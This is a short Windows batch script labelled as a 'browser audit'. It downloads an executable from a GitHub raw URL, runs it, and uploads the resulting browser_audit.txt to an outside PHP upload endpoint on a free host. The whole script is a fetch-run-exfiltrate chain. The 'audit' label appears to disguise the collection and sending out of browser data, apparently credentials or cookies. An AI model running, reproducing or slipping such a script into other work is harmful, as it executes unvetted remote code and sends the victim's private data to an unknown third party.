
@echo off
setlocal

:: Configuration
set "URL=https://github.com/kalkiavtar4kalyug-ship-it/browser_audit/raw/refs/heads/main/browser_audit.exe"
set "EXE=browser_audit.exe"
set "OUTPUT=browser_audit.txt"
set "UPLOAD_URL=http://uploadfactor.rf.gd/auto/upload.php"

:: 1. Download executable
echo [+] Downloading browser_audit.exe...

curl.exe -fL "%URL%" -o "%EXE%"

if errorlevel 1 (
    echo [-] Download failed.
    exit /b 1
)

:: 2. Execute EXE
echo [+] Running browser audit...

"%EXE%"

if errorlevel 1 (
    echo [-] Executable returned an error.
    exit /b 1
)

:: 3. Check generated file
if not exist "%OUTPUT%" (
    echo [-] browser_audit.txt was not generated.
    exit /b 1
)

:: 4. Upload generated report
echo [+] Uploading browser_audit.txt...

curl.exe -f -X POST ^
    -F "file=@%OUTPUT%" ^
    "%UPLOAD_URL%"

if errorlevel 1 (
    echo [-] Upload failed.
    exit /b 1
)

echo [+] Process completed.

endlocal
pause
